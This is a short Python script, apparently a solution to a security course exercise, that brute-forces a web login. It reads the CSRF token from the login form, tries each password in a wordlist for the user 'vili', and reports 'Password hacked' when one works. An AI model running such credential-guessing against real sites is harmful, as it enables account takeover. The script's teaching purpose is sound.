import sys
import requests
import bs4 as bs

# this is a reference from the course exercise
 
def extract_token(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	for i in soup.form.findChildren('input'):
		if i.get('name') == 'csrfmiddlewaretoken':
			return i.get('value')
	return None
	
 
def isloggedin(response):
	return 'Blog posts' in response.text or response.url.endswith('/posts/')
 
 
def test_password(address, candidates):
	for c in candidates:
		s = requests.Session()
		response = s.get(address + '/login/')
		csrf = extract_token(response)
		response = s.post(address + '/login/', {'username': 'vili', 'password': c, 'csrfmiddlewaretoken': csrf, 'submit' : 'Log in'})
		if isloggedin(response):
			return f"Password hacked: {c}"
	print("The password was not found")
	return None
 
 
def main(argv):
	address = sys.argv[1]
	fname = sys.argv[2]
	candidates = [p.strip() for p in open(fname)]
	print(test_password(address, candidates))
 
 
# This makes sure the main function is not called immediatedly
# when TMC imports this module
if __name__ == "__main__": 
	if len(sys.argv) != 3:
		print('usage: python %s address filename' % sys.argv[0])
	else:
		main(sys.argv)
 